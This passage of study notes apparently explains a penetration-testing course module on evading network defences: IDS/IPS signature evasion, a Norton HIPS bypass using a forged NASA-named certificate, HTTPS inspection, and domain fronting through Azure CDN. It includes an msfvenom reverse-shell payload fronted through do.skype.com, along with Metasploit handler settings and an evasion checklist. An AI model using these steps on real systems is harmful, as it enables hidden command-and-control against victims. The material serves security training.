| Blocking method | Returns sinkhole IP | Returns block page |
| Logging | DNS query logs | Full HTTP request/response logs |
| Can modify traffic | No | Yes (can change headers) |
| HTTPS inspection | No | Yes (with SSL inspection) |
| User-Agent filtering | No | Yes |
| Category filtering | Yes | Yes (more granular) |
| SIEM integration | Sometimes | Almost always |

```
Key takeaway: The proxy is the most dangerous single inspection point
              because it sees EVERYTHING about your HTTP traffic.

              Making traffic look like a real browser
              is the most important bypass technique.
```


## IDS/IPS Sensors — Full Explanation

---

## 1. IDS vs IPS: Key Differences

```
IDS (Intrusion Detection System):
  → PASSIVE device — NOT inline with traffic
  → Can only ALERT (cannot block)
  → Copies traffic for analysis
  → Like a security camera — watches but can't stop

IPS (Intrusion Prevention System):
  → ACTIVE device — sits INLINE with traffic
  → Can BLOCK traffic in real time
  → Like a security guard — watches AND stops

Host-based IPS (HIPS):
  → Runs ON the endpoint itself
  → Full access to the machine's network stack
  → Integrated into security suites (Norton 360, Symantec)
  → Harder to bypass because it's on the target machine
```

---

## 2. How IDS/IPS Actually Works

### IP Fragmentation and Reassembly
```
Large data chunks are FRAGMENTED across the network:
  → Each network link has an MTU (Maximum Transmission Unit)
  → Data larger than MTU gets split into multiple packets
  → Example: 10KB payload → split into 7 packets of ~1460 bytes

IDS/IPS must:
  1. COLLECT all fragments
  2. REASSEMBLE them in the correct order
  3. THEN inspect the full content

This is computationally expensive but necessary
because attacks are often split across fragments
to try to evade inspection.
```

### Signature-based detection
```
IDS/IPS signatures work like AV signatures but for NETWORK TRAFFIC:

  Analyst captures malicious traffic
        ↓
  Identifies UNIQUE patterns in the payload
        ↓
  Writes a rule that matches that specific pattern
        ↓
  Rule is deployed to all sensors

Signatures must be very PRECISE:
  → Too broad = false positives (blocks legitimate traffic)
  → Too narrow = missed detections (attacker changes one byte)
  → This precision works IN OUR FAVOR as attackers
```

---

## 3. Real Example #1: Meterpreter Signature (Images 1 & 2)

### Image 1: Wireshark packet capture of Meterpreter traffic (Figure 12)

```
Wireshark capture showing:
Source          Destination     Protocol  Length  Info
192.168.174.1   192.168.174.137 TCP       66      [SYN] — connection start
192.168.174.137 192.168.174.1   TCP       66      [SYN, ACK]
192.168.174.1   192.168.174.137 TCP       54      [ACK]
192.168.174.1   192.168.174.137 HTTP      226     POST /SRlQ_B9FFDv9zh1xO2ytz/ HTTP/1.1  ←
192.168.174.137 192.168.174.1   TCP       54      [ACK]
192.168.174.137 192.168.174.1   HTTP      167     HTTP/1.1 200 OK
...

The highlighted POST request is the key finding.
```

**The URI pattern Didier Stevens identified:**
```
POST /SRlQ_B9FFDv9zh1xO2ytz/ HTTP/1.1
       ↑    ↑
       │    └── 16 random alphanumeric characters
       └── 4-5 alphanumeric characters + underscore

Pattern: [4-5 alphanumeric chars]_[16 random alphanumeric chars]

This URI pattern was HARDCODED in Meterpreter's source code
→ Every Meterpreter connection used this exact format
→ Perfect candidate for a signature rule
```

### Image 2: TCP Stream details (Figure 13)

```
Stream Content:
POST /SRlQ_B9FFDv9zh1xO2ytz/ HTTP/1.1
User-Agent: Mozilla/4.0 (compatible; MSIE 6.1; Windows NT)
Host: 192.168.174.137
Content-Length: 4
Cache-Control: no-cache

RECV                        ← 4-byte hardcoded payload
─────────────────────────────
HTTP/1.1 200 OK
Content-Type: application/octet-stream
Connection: close
Server: Apache
Content-Length: 0
```

**What makes this detectable:**
```
1. The URI pattern: [checksum]_[16 random chars]
2. The 4-byte "RECV" string in the payload body
3. The specific User-Agent: Mozilla/4.0 (MSIE 6.1; Windows NT)
   → This is Internet Explorer 6.1 — extremely outdated
   → Red flag in any modern environment

Combined signature rule:
  → HTTP POST request
  → URI matches [a-z0-9]{4,5}_[a-z0-9]{16}
  → Body contains "RECV"
  → Matches = Meterpreter detected

Note: Meterpreter's source code was later UPDATED
→ This specific signature is now invalid
→ But the METHODOLOGY of signature creation remains
```

---

## 4. Real Example #2: Cobalt Strike Signature (Image 3)

### Image 3: Hex dump of Cobalt Strike HTTP response (Figure 14)

```
Hex dump analysis:
00000000: 48 54 54 50 2f 31 2e 31  20 32 30 30 20 4f 4b 20
          H  T  T  P  /  1  .  1     2  0  0     O  K  [20]
                                                          ↑
                                                   EXTRA SPACE!

ASCII: "HTTP/1.1 200 OK " ← note the trailing space
                         ↑ This space should NOT be here

Standard HTTP:  "HTTP/1.1 200 OK\r\n"
Cobalt Strike:  "HTTP/1.1 200 OK \r\n"
                                 ↑
                    One extra space (0x20 byte)
                    after the status code
```

**Why this matters:**
```
HTTP/1.1 protocol standard:
  Correct format: "HTTP/[version] [status_code] [reason_phrase]\r\n"
  Example:        "HTTP/1.1 200 OK\r\n"

Cobalt Strike deviated:
  Added ONE extra space after "OK"
  "HTTP/1.1 200 OK \r\n"
                 ↑
            0x20 byte here

Fox-It security researchers found this anomaly:
  → Wrote a Snort rule matching HTTP responses with this extra space
  → Detected ALL Cobalt Strike C2 traffic on the network
  → Published the rule publicly

The fix: Remove the extra space from Cobalt Strike's response
→ Signature immediately becomes invalid
→ This shows how SMALL the difference needs to be
```

---

## 5. Case Study: Bypassing Norton HIPS with Custom Certificates

### The setup
```
Norton 360 / Symantec Endpoint Protection:
  → Host-based IPS (HIPS)
  → Integrated into the endpoint OS
  → Can inspect ALL HTTPS traffic from the machine
  → Has signatures for known C2 frameworks

What it detects:
  → Standard Meterpreter HTTPS certificates
  → Even though Meterpreter RANDOMIZES the certificate
  → Norton has signatures for the STRUCTURE of those certificates
```

### Figures 15-19: Norton installation and configuration
```
Figure 15: Norton 360 installer running on Windows 10 victim
Figure 16: Norton popup alert:
           "Meterpreter Reverse HTTPS" — connection immediately blocked

Figure 17: Norton alert details show:
  → Attacker IP and port (Kali machine)
  → Local IP and port (victim machine)
  → Date and time
  → Alert description: "Meterpreter Reverse HTTPS"

Figure 18: Norton Security → Advanced settings panel
Figure 19: Switching OFF "Intrusion Prevention" to investigate the cert
```

### Figures 20-21: Default Meterpreter certificates
```
Figure 20: First connection — self-signed certificate with random fields
           Subject, Issuer, Serial Number = all random values

Figure 21: Second connection — COMPLETELY different certificate
           → Meterpreter generates a NEW random cert every time
           → Attempts to evade signature detection by randomizing
           → But Norton detects BOTH certificates

Why randomization isn't enough:
  → Norton doesn't match on specific field VALUES
  → Norton matches on STRUCTURAL patterns of Meterpreter certs
  → Maybe: specific key sizes, extension patterns, or encoding quirks
  → Randomizing text fields doesn't change the structure
```

### Two possible reasons for detection
```
Hypothesis 1: Norton blocks ALL self-signed certificates
  → Self-signed = not issued by a trusted CA
  → Solution: Get a real certificate from Let's Encrypt (free, 90-day)
  → Requires owning the domain
  → Best option if you have a clean domain

Hypothesis 2: Norton has signatures for Meterpreter cert structure
  → More likely because self-signed certs ARE common legitimately
  → Solution: Create our own self-signed cert with custom fields
  → If this bypasses Norton → confirms hypothesis 2
```

### Generating a custom certificate with OpenSSL

```bash
# Generate a self-signed certificate pretending to be NASA
openssl req -new -x509 -nodes -out cert.crt -keyout priv.key

# Options explained:
# req    → work with certificate requests
# -new   → generate a new certificate
# -x509  → output self-signed cert (not a signing request)
# -nodes → do NOT encrypt the private key
# -out   → output file for the certificate
# -keyout → output file for the private key

# Interactive prompts — fill with fake but legitimate-looking data:
Country Name (2 letter code) [AU]: US
State or Province Name [Some-State]: TX
Locality Name (city) []: Houston
Organization Name [Internet Widgits Pty Ltd]: NASA
Organizational Unit Name []: JSC
Common Name (server FQDN) []: nasa.gov
Email Address []: info@nasa.gov
```

```bash
# Combine private key and certificate into a single .pem file
# Metasploit requires both in one file
cat priv.key cert.crt > nasa.pem
```

### Fixing OpenSSL cipher compatibility
```bash
# Edit /etc/ssl/openssl.cnf
# Find this line:
CipherString=DEFAULT@SECLEVEL=2

# Change it to:
CipherString=DEFAULT

# Why: SECLEVEL=2 restricts which ciphers can be used
# This restriction causes the reverse HTTPS shell to fail
# Setting it to DEFAULT allows all cipher suites
# This is necessary for Metasploit's SSL to work correctly
```

### Configuring Metasploit to use the custom certificate
```bash
msf5 exploit(multi/handler) > set HandlerSSLCert /home/kali/self_cert/nasa.pem
handlersslcert => /home/kali/self_cert/nasa.pem

msf5 exploit(multi/handler) > exploit
[*] Started HTTPS reverse handler on https://192.168.119.120:4443
```

### Figure 22: Result
```
Browser on victim shows:
  → Certificate error (expected — still self-signed)
  → BUT the certificate shows: Organization = NASA, nasa.gov

Norton's IPS:
  → Does NOT trigger an alert
  → The custom certificate bypassed the signature

Conclusion confirmed:
  Norton was detecting FIELD-LEVEL PATTERNS in Meterpreter certs
  NOT just "self-signed = bad"
  
  Changing those field values to look legitimate → bypass succeeded
```

---

## 6. The Bypass Strategy: Summary

### Why IDS/IPS signatures are bypassable
```
Signature requirements:
  → Must be SPECIFIC enough to avoid false positives
  → Must match EXACTLY to trigger

This precision = our advantage:
  → Change ONE byte in the URI pattern → signature misses
  → Remove ONE extra space → Cobalt Strike undetected
  → Change certificate fields → Norton bypassed

The more specific the signature, the easier it is to evade.
```

### Framework configuration options for evasion
```
Most major C2 frameworks allow customization:

Meterpreter (Metasploit):
  → HttpUserAgent       ← set custom User-Agent
  → HandlerSSLCert      ← set custom SSL certificate
  → HttpHost            ← set custom Host header
  → URI patterns        ← configurable in profiles
  → Stager sleep time   ← change beaconing interval

Cobalt Strike:
  → Malleable C2 profiles ← customize EVERY aspect of traffic
  → HTTP headers, URIs, response bodies, timing

Empire/Covenant:
  → HTTP listeners with configurable headers and paths
```

### Pre-engagement IDS/IPS checklist
```
✅ Check if target uses IDS/IPS (Snort, Suricata, Palo Alto, etc.)
✅ Customize URI patterns (avoid default Meterpreter patterns)
✅ Set a realistic User-Agent (matching target's browser)
✅ Generate custom SSL certificate (not Meterpreter's default)
✅ Consider using Let's Encrypt cert (most trusted option)
✅ Test traffic against Snort rules before engagement
✅ Configure realistic beaconing intervals (not constant polling)
✅ Follow proper HTTP protocol standards (no extra spaces!)
✅ Consider using malleable C2 profiles if available
```

---

## 7. The Big Picture: What We've Learned So Far

```
Defense Layer  │ What it blocks              │ Our bypass
───────────────┼─────────────────────────────┼─────────────────────────────
DNS Filter     │ Malicious/uncategorized     │ Aged domain + good category
               │ domains                     │
Web Proxy      │ Bad URLs, User-Agents,      │ Proxy-aware payload,
               │ uncategorized hosts         │ correct User-Agent, CDN domain
IDS/IPS        │ Known traffic PATTERNS      │ Customize tool signatures,
               │ of C2 frameworks            │ custom certificates, URIs
```

```
Key insight across ALL three layers:
  → They all rely on KNOWN PATTERNS
  → Change the pattern → bypass the detection
  → The more custom your traffic looks, the safer you are
  → "Looking normal" is the universal bypass strategy
```

# Detailed Explanation of the Document

This document is a module from an advanced penetration testing course (Offensive Security's PEN-300/Evasion Techniques course). It covers **network defense evasion** — specifically how penetration testers can operate without being detected by enterprise security infrastructure. Let me break down every concept in exhaustive detail.

---

# PART 1: Full Packet Capture Devices

## What They Are

Full packet capture (FPC) devices record **every single packet** that traverses a network segment. Unlike flow-based monitoring (NetFlow) which only records metadata (source/dest IP, ports, byte counts), FPC stores the **complete payload** of every packet.

**Examples mentioned:**
- **RSA NetWitness** — commercial, enterprise-grade. Widely deployed in large organizations. Captures, indexes, and makes all traffic searchable. Has powerful session reconstruction and protocol analysis.
- **Moloch** — free, open-source alternative. (Note: Moloch has since been renamed **Arkime**.) It indexes PCAP data in Elasticsearch, providing a web interface for searching and analyzing captured traffic.

## What They Can Do

These systems provide:
1. **Deep Packet Inspection (DPI)** — examining the actual content of packets, not just headers.
2. **Protocol analysis** — understanding application-layer protocols (HTTP, DNS, SMB, etc.) and reconstructing sessions.
3. **Rich, searchable metadata** — extracting fields like URLs, user-agents, DNS queries, TLS certificate subjects, file hashes from downloads, etc.
4. **Retrospective analysis** — because everything is stored, analysts can go back and search for indicators of compromise (IOCs) after the fact.

## The Penetration Tester's Perspective

The document makes a crucial philosophical point: **you cannot evade full packet capture** (it records everything), so the goal shifts to **not standing out**. The analogy: you can't hide from a security camera that records everything, but you can dress and act like everyone else so nobody reviews your footage.

**Tactics for lowering your profile:**
1. **Apply proxy and DNS filter evasion techniques** (covered earlier in the course) — these reduce the anomalies in your traffic.
2. **Lab-test your tools with Wireshark first** — before deploying any tool, capture its traffic in a controlled environment and ask: "Does this look like normal traffic?" Tools that generate obviously malicious patterns (weird user-agents, unusual protocols, beaconing at exact intervals) will be flagged.
3. **Consider geolocation** — FPC systems log the geographic location of IP addresses. If your target is a US company that only transacts with US-based services, a C2 server in Eastern Europe or Asia will immediately raise suspicion. The perceived location of your C2 infrastructure matters as much as the traffic content.

## Key Takeaway

| Aspect | Detail |
|---|---|
| Can you evade it? | No — it records everything |
| Goal | Blend in, don't stand out |
| Key tactics | Realistic traffic (test in lab), proxy/DNS evasion, geolocation awareness |

---

# PART 2: HTTPS Inspection

## What It Is

HTTPS inspection is essentially a **corporate-sanctioned man-in-the-middle attack**. The organization decrypts all outgoing HTTPS traffic, inspects it, then re-encrypts it and sends it on its way.

## How It Works Architecturally

1. The inspection device sits at the **Internet Edge** (the boundary between the corporate network and the internet).
2. When a client initiates a TLS connection to `www.example.com`, the inspection device intercepts it.
3. The device presents its **own certificate** to the client (signed by the organization's internal Certificate Authority, which all corporate machines trust).
4. The client accepts this certificate (because it trusts the corporate CA) and establishes an encrypted connection with the inspection device.
5. The inspection device, acting as a client, establishes a **separate TLS connection** to the real `www.example.com`.
6. Traffic flows: Client ↔ (encrypted) ↔ Inspection Device ↔ (encrypted) ↔ Real Server.
7. The device decrypts, inspects, and re-encrypts traffic in both directions.

**Why it's on a dedicated device:** Decrypting and re-encrypting all traffic is computationally expensive (asymmetric crypto operations for every connection). Most organizations offload this to specialized hardware.

## Why It's Effective

- The client machine trusts the inspection device's certificate because it's signed by the organization's CA (which is in the machine's trust store).
- The client has no idea it's talking to an intermediary — from its perspective, it's talking directly to `www.example.com`.
- All traffic content is visible to the inspection device.

## Why It's Hard to Bypass

The document is blunt: **"There is no easy way to bypass HTTPS inspection devices."** If you're using HTTPS and inspection is in place, your traffic **will** be decrypted and inspected. The certificate is valid, the connection succeeds, and the device sees everything.

## Mitigation 1: TLS Certificate Pinning (Abort on Inspection)

This is a **self-preservation** technique, not a bypass. If you can't avoid inspection, you can at least avoid exposing your payload.

**How it works in Meterpreter:**
1. You (the attacker) generate your own TLS certificate for your C2 server.
2. You configure the Meterpreter stager/payload to **only trust that specific certificate** by comparing certificate hashes.
3. If the certificate presented during the TLS handshake doesn't match (which it won't if an inspection device is intercepting — the device presents its own certificate), **Meterpreter terminates itself** before any malicious payload is transmitted.
4. This prevents the inspection device (and the defenders) from capturing your payload, analyzing it, and developing signatures.

**Meterpreter options:**
- `StagerVerifySSLCert` → set to `true` (enables certificate verification)
- `HandlerSSLCert` → specify the certificate you trust

**Limitation:** This doesn't let you communicate — it just prevents you from being caught. It's a "burn the evidence" approach.

## Mitigation 2: Domain Categorization

Many organizations configure their HTTPS inspection devices to **skip inspection for certain categories** of traffic, typically due to:
- **Privacy concerns** (banking, healthcare)
- **Legal compliance** (financial services regulations)
- **Performance** (some high-bandwidth categories like streaming)
- **Technical limitations** (certificate-pinned applications like some banking apps)

**The technique:** If you can get your domain categorized as "banking" (or another exempt category) in commercial categorization databases (like Bluecoat/Symantec, Websense/Forcepoint, Palo Alto's PAN-DB), the inspection device may **not decrypt** your traffic.

**Double benefit:** Since your traffic remains encrypted, it also bypasses:
- Deep packet inspection systems
- IDS/IPS signatures (they can't see inside the encrypted stream)
- Full packet capture analysis (they capture encrypted bytes)

**How domains get categorized:**
- Some CDN providers let you influence categorization
- Aged domains with specific content patterns get categorized automatically
- Sometimes you can request re-categorization from vendors (social engineering)

## Key Takeaway

| Aspect | Detail |
|---|---|
| Can you bypass it? | Not easily — assume inspection happens |
| Mitigation 1 | Certificate pinning → payload self-terminates if intercepted |
| Mitigation 2 | Domain categorization → exempt categories skip inspection |
| Bonus | Categorized + encrypted = bypass other systems too |

---

# PART 3: Domain Fronting (The Core Technique)

## The Fundamental Problem

Penetration testers almost always face **egress traffic filtering** — the organization blocks or inspects outbound connections to prevent C2 communication. Common egress controls:
- **DNS filters** — block resolution of known-bad domains
- **Proxy filters** — block HTTP/HTTPS to unauthorized domains
- **IDS/IPS** — detect malicious traffic patterns
- **HTTPS inspection** — decrypt and inspect encrypted traffic
- **Full packet capture** — record everything for later analysis

Domain fronting is a technique that can bypass **multiple of these simultaneously**.

## Origins

- First described around **2012** (credited to df_bryceboe) as a way to circumvent internet censorship systems (like the Great Firewall of China).
- Adopted by malware authors — notably **APT29** (Cozy Bear, Russian SVR).
- Integrated into penetration testing tools: **Meterpreter, Empire, Covenant**.

## The Core Concept: TLS and HTTP Are Independent

This is the foundational insight. When you make an HTTPS request, two separate things happen:

1. **TLS handshake** — establishes an encrypted tunnel. The **SNI field** in the TLS Client Hello tells the server which domain you want (so it can present the right certificate). **This is visible to network monitors.**

2. **HTTP request** — sent inside the encrypted tunnel. The **Host header** tells the web server which virtual host you want. **This is hidden from network monitors** (unless HTTPS inspection is in place).

**The mismatch:** These two values don't have to match. You can set the SNI to `legitimate-domain.com` and the HTTP Host header to `your-c2-endpoint.com`. If the CDN provider supports it, the CDN will route based on the Host header and serve your C2 content — while the network only sees a connection to `legitimate-domain.com`.

## Foundational Concepts Explained

### HTTP Host Headers and Virtual Hosting

**Traditional web architecture:**
- One server = one website = one IP address
- Client resolves `www.example.com` → IP → connects → requests content
- The server knows which site to serve because there's only one site

**Virtual hosting (modern architecture):**
- Multiple websites share one IP address
- The server needs to know which site you want
- The **Host header** in the HTTP request specifies this:

```http
GET /index.html HTTP/1.1
Host: www.example.com
User-Agent: Mozilla/5.0 ...
Accept: */*
```

**Why the Host header exists:** After DNS resolution, the domain name is "lost" — the TCP connection only knows the IP address. The Host header re-introduces the domain name at the application layer.

**NGINX configuration example:**
```nginx
server {
    listen 80;
    listen [::]:80;
    root /var/www/example.com/html;
    index index.html index.htm index.nginx-debian.html;
    server_name example.com www.example.com;
    location / {
        try_files $uri $uri/ =404;
    }
}
```

- `server_name` — which domains this config block handles
- `root` — which content directory to serve for those domains
- Multiple `server {}` blocks = multiple virtual hosts on one server

### TLS SNI (Server Name Indication)

**The problem with virtual hosting + TLS:**
- With HTTP, the Host header (in the first request) tells the server which site you want.
- With HTTPS, the HTTP request is encrypted — the server can't see the Host header until after the TLS handshake completes.
- But the server needs to know **which certificate to present** during the TLS handshake (before encryption is established).

**The solution — SNI:**
- The client includes the **Server Name Indication** field in the "TLS Client Hello" packet.
- This tells the server which domain the client wants, so the server can select the correct certificate.
- **Critically: SNI is sent in plaintext** (before encryption is established). Network monitors can see it.

**The flow:**
1. Client → "TLS Client Hello" with SNI = `www.example.com` (visible to monitors)
2. Server → "TLS Server Hello" with certificate for `www.example.com`
3. TLS tunnel established (encrypted)
4. Client → HTTP request with `Host: www.example.com` (hidden from monitors)
5. Server → HTTP response (hidden from monitors)

### Content Delivery Networks (CDNs)

**What CDNs do:**
- Geographically distributed network of servers
- Cache and serve content from multiple websites
- Reduce latency (content served from nearby edge servers)
- Absorb DDoS attacks
- Provide TLS termination

**How CDNs fit in:**
- `www.example.com` is pointed (via DNS **CNAME record**) to a CDN endpoint like `something.azureedge.net`.
- When a client resolves `www.example.com`, DNS recursively resolves `something.azureedge.net` to the CDN's IP.
- Traffic goes to the CDN, not the origin server.
- The CDN uses the **HTTP Host header** to determine which website's content to serve.
- The CDN fetches/caches content from the origin server.

**The key enabler for domain fronting:** CDN endpoints serve content for **many different domains**. The CDN decides what to serve based on the Host header. If the CDN doesn't validate that the SNI matches the Host header, domain fronting works.

## The Domain Fronting Attack Flow (Step by Step)

**Setup:**
- You control `malicious.com` (your C2 server)
- You create a CDN endpoint: `cdn2222.someprovider.com` → proxies to `malicious.com`
- `good.com` is a legitimate domain also on the same CDN: `cdn1111.someprovider.com`
- `malicious.com` is blocked by the target; `good.com` is allowed

**The attack:**

1. **DNS resolution:** Client resolves `good.com`. DNS returns a CNAME to `cdn1111.someprovider.com`, which resolves to the CDN endpoint's IP (e.g., `192.168.1.1`).
2. **TLS handshake:** Client connects to the CDN at `192.168.1.1` and sets **SNI = `good.com`**. The CDN presents the certificate for `good.com`. The TLS tunnel is established.
3. **HTTP request:** Inside the encrypted tunnel, the client sends an HTTP request with **`Host: cdn2222.someprovider.com`** (your CDN endpoint).
4. **CDN routing:** The CDN sees the Host header and routes the request to your origin server (`malicious.com`). It serves your content.
5. **Result:** The network monitor saw:
   - DNS request for `good.com` (allowed)
   - TLS connection to `good.com`'s IP with SNI = `good.com` (allowed)
   - Encrypted traffic (unreadable without HTTPS inspection)

   The monitor did **not** see:
   - Any connection to `malicious.com`
   - Any DNS request for `malicious.com`
   - The actual Host header (`cdn2222.someprovider.com`)

**This bypasses:**
- **DNS filters** — DNS resolves a legitimate domain
- **Proxy/domain filters** — the visible domain is trusted
- **IDS/IPS** — traffic looks like normal traffic to a legitimate domain
- **HTTPS inspection** (if absent) — the Host header is hidden inside encryption

## Caveats and Limitations

1. **CDN provider policies:** Some CDNs block mismatched SNI/Host. The document notes that **Google and Amazon** block requests where SNI ≠ Host header. **Microsoft Azure** (at the time of writing) did not.

2. **HTTPS inspection:** If the target decrypts traffic, the Host header becomes visible, and the mismatch is detectable.

3. **Certificate validation:** The certificate presented is for the fronted domain (`good.com`), not your domain. This is fine for the attack (the client doesn't care — it initiated the connection to `good.com`), but it means your C2 server must accept TLS connections where the certificate doesn't match its own domain.

4. **Region/tier matters:** As shown in the Azure example, different CDN regions or pricing tiers may not support fronting correctly.

---

# PART 4: Domain Fronting with Azure CDN — Detailed Walkthrough

This is a practical, step-by-step demonstration.

## Prerequisites
- A domain you control (`meterpreter.info` pointing to an Ubuntu VM at DigitalOcean, IP `138.68.99.177`)
- An Azure subscription
- An internet-accessible machine

## Step 1: Create the Azure CDN

1. Azure Portal → **Create Resource** → Search for "CDN"
2. Click **Create**
3. Configure:

| Field | Value | Notes |
|---|---|---|
| **Name** | Arbitrary | Just a label for the CDN profile |
| **Subscription** | Your subscription | Billing |
| **Resource group** | New or existing | Use `-rg` suffix for new |
| **RG location** | Arbitrary geographic area | Where the CDN profile metadata lives |
| **Pricing tier** | **Standard Verizon** | Critical choice — see below |
| **CDN endpoint name** | `offensive-security` | Becomes `offensive-security.azureedge.net` |
| **Origin type** | **Custom origin** | Because you're pointing to your own server |
| **Origin hostname** | `meterpreter.info` | Your actual C2 server |

**Why "Standard Verizon"?** The document explicitly states:
- "Standard Microsoft" tier creates **issues with TLS** and caching is **not as flexible**
- "Standard Verizon" was found to be **most reliable** for domain fronting

## Step 2: Wait for Deployment

- Azure takes about **90 minutes** to fully set up the CDN.
- You'll receive a notification when ready.
- Verify in **Home → All Resources → [your CDN profile] → Overview**.

## Step 3: Disable Caching

**Why:** Caching breaks C2 channels. Reverse shells are **not static** — each request returns a unique response (new commands, unique session IDs, etc.). If the CDN caches a response, the C2 channel breaks (the client gets a stale cached response instead of fresh commands).

**How:**
1. Select your **Endpoint** → **Caching rules**
2. Set **Caching behavior** to **"Bypass cache"**
3. Set **Query string caching behavior** to **"Bypass caching for query strings"**
4. Save and wait up to **30 minutes** for propagation

## Step 4: Test Basic Connectivity

Before doing anything complex, verify the CDN → origin path works.

**On the origin server (`meterpreter.info` / `138.68.99.177`):**

Test HTTP:
```bash
sudo python3 -m http.server 80
```
(`sudo` needed because port 80 is privileged — below 1024)

Test HTTPS with a Python script:
```python
from http.server import HTTPServer, SimpleHTTPRequestHandler
import ssl
import socketserver

httpd = socketserver.TCPServer(('138.68.99.177', 443), SimpleHTTPRequestHandler)

httpd.socket = ssl.wrap_socket(httpd.socket, 
        keyfile="key.pem", 
        certfile='cert.pem', server_side=True)

httpd.serve_forever()
```

```bash
sudo python3 httpsserver.py
```

**From the attacker machine (Kali):**
```bash
# Test HTTP through the CDN
curl http://offensive-security.azureedge.net
# Should return a directory listing from the Python server

# Test HTTPS through the CDN
curl -k https://offensive-security.azureedge.net
# -k accepts the self-signed certificate
```

Both should return the Python server's directory listing HTML. This confirms: **Client → CDN → Origin server** works for both HTTP and HTTPS.

## Step 5: Find a Frontable Domain

**Requirement:** The fronted domain must be hosted on the **same CDN** (Azure/`azureedge.net` in this case).

**Tool:** `FindFrontableDomains` by Steve Borosh (@rvrsh3ll)

```bash
git clone https://github.com/rvrsh3ll/FindFrontableDomains
cd FindFrontableDomains/
sudo ./setup.sh
```

**How it works:**
1. Takes a root domain (e.g., `outlook.com`)
2. Enumerates subdomains using multiple sources: Baidu, Yahoo, Google, Bing, Ask, Netcraft, DNSdumpster, Virustotal, ThreatCrowd, SSL Certificates, PassiveDNS
3. For each subdomain, checks if it's hosted on a CDN network
4. Reports which subdomains are "frontable"

**Attempt 1 — outlook.com:**
```bash
python3 FindFrontableDomains.py --domain outlook.com
```
- Found 2,553 unique subdomains
- Found `assets.outlook.com` → `outlook-assets.azureedge.net` (frontable)
- **Test failed:** `curl --header "Host: offensive-security.azureedge.net" http://assets.outlook.com` returned **blank**

**Why it failed:** The CDN used by `assets.outlook.com` is in a **different region or pricing tier**. This drastically affects fronting ability. The CDN edge that serves `assets.outlook.com` doesn't route to your endpoint.

**Attempt 2 — skype.com:**
```bash
python3 FindFrontableDomains.py --domain skype.com
```
- Found many frontable domains:
  - `clientlogin.cdn.skype.com` → `az866562.vo.msecnd.net`
  - `latest-swx.cdn.skype.com` → `e458.wpc.azureedge.net`
  - `do.skype.com` → `skype-do.azureedge.net` ✓
  - `swc.cdn.skype.com` → `swc.azureedge.net`
  - ...and more

**Test `do.skype.com`:**
```bash
curl --header "Host: offensive-security.azureedge.net" http://do.skype.com
```
- **Success!** Returned the Python server's directory listing.
- This proves domain fronting works: the request went to `do.skype.com` (SNI/DNS), but the Host header routed it to your CDN endpoint → your origin server.

## Step 6: Analyze the Traffic with Wireshark

**HTTP test analysis:**
1. **DNS request:** Client asks for `do.skype.com`
2. **DNS response:** `do.skype.com` is a **CNAME** → eventually resolves to `152.199.19.161`
3. **TCP connection:** Client connects to `152.199.19.161`
4. **HTTP request (Follow TCP Stream):** The Host header is `offensive-security.azureedge.net` — but this is only visible because it's HTTP (unencrypted). A proxy could see this.

**HTTPS test analysis:**
```bash
curl --header "Host: offensive-security.azureedge.net" https://do.skype.com
```
- Returns same content as HTTP test (the Python directory listing)
- Wireshark shows **encrypted HTTPS traffic** to the same IP (`152.199.19.161`)
- **Certificate inspection:** The certificate is **Microsoft's certificate** for `do.skype.com`
- **Subject Alternative Names (SAN):** The certificate is valid for **99 different domains** — a single certificate covers 99 domains and uses the same encryption key

**Why this is powerful:** To a network monitor:
- DNS resolves `do.skype.com` (legitimate Microsoft domain)
- TLS connection to Microsoft's IP with Microsoft's certificate
- Encrypted traffic (content unreadable without HTTPS inspection)
- **Looks like normal Skype traffic** — which most organizations allow and don't scrutinize

## Step 7: Configure the Meterpreter Payload and Listener

**Create the payload:**
```bash
msfvenom -p windows/x64/meterpreter/reverse_http \
  LHOST=do.skype.com \
  LPORT=80 \
  HttpHostHeader=offensive-security.azureedge.net \
  -f exe > http-df.exe
```

**Key options:**
- `LHOST=do.skype.com` — the payload connects to this domain (the fronted domain)
- `LPORT=80` — port 80 (HTTP)
- `HttpHostHeader=offensive-security.azureedge.net` — sets the HTTP Host header to your CDN endpoint

**Configure the listener (on the origin server):**
```
msf5 exploit(multi/handler) > set LHOST do.skype.com
msf5 exploit(multi/handler) > set OverrideLHOST do.skype.com
msf5 exploit(multi/handler) > set OverrideRequestHost true
msf5 exploit(multi/handler) > set HttpHostHeader offensive-security.azureedge.net
msf5 exploit(multi/handler) > run -j
```

**Why these advanced options are needed:**

Meterpreter uses a **staged payload** — the first stage is tiny and connects back to fetch the second (larger) stage. The problem:
- The first stage connects to `do.skype.com` (good — fronted)
- But the **second stage** would normally connect directly to the **actual IP** of the listener (your real C2 IP, `138.68.99.177`) — **bad!** This would expose your real infrastructure.

**Solutions:**
- `OverrideLHOST do.skype.com` — tells the handler to tell the second stage to connect to `do.skype.com` instead of the real IP
- `OverrideRequestHost true` — ensures the second stage's HTTP request also uses the correct Host header
- `HttpHostHeader offensive-security.azureedge.net` — sets the Host header for the handler's responses

**Expected error:**
```
[-] Handler failed to bind to 152.199.19.161:80
[*] Started HTTP reverse handler on http://0.0.0.0:80
```

**Why:** Metasploit tries to bind to `152.199.19.161` (the IP that `do.skype.com` resolves to), but that IP belongs to Microsoft, not your machine. It fails, then **failover binds to all local interfaces** (`0.0.0.0:80`). This is fine — the handler is listening and will receive connections routed through the CDN.

## Step 8: Execute and Verify

**Execute the payload on the target.** The handler shows:
```
[*] http://do.skype.com:80 handling request from 152.195.142.158; 
    (UUID: mbgovmvr) Staging python payload (53985 bytes) ...
[*] Meterpreter session 3 opened (138.68.99.177:80 -> 152.195.142.158:54524)
```

- The request comes from `152.195.142.158` — an **Azure CDN IP**, not the target's IP. The CDN is proxying the connection.
- The session opens successfully.
- `getuid` returns `Server username: offsec` — shell works.

**Wireshark verification:**
- TCP packets show connection to `152.199.19.161` (Microsoft/Skype IP)
- HTTP Host headers (Follow TCP Stream) show `offensive-security.azureedge.net`
- **Everything confirms domain fronting is working end-to-end**

## Why This Is Remarkably Effective

The traffic appears as:
- **DNS:** Resolution of `do.skype.com` (legitimate)
- **TLS:** Connection to Microsoft's IP with Microsoft's certificate (legitimate)
- **Content:** Encrypted (unreadable without HTTPS inspection)
- **Domain reputation:** Skype is trusted, commonly used for business meetings, rarely blocked

**Simultaneously bypasses:**
1. DNS filters (resolves legitimate domain)
2. Proxy/domain filters (connects to trusted domain)
3. IDS/IPS (traffic looks normal)
4. HTTPS inspection (if absent — content stays encrypted)
5. Full packet capture analysis (captures encrypted bytes to a legitimate destination)

---

# Summary: How All Three Topics Connect

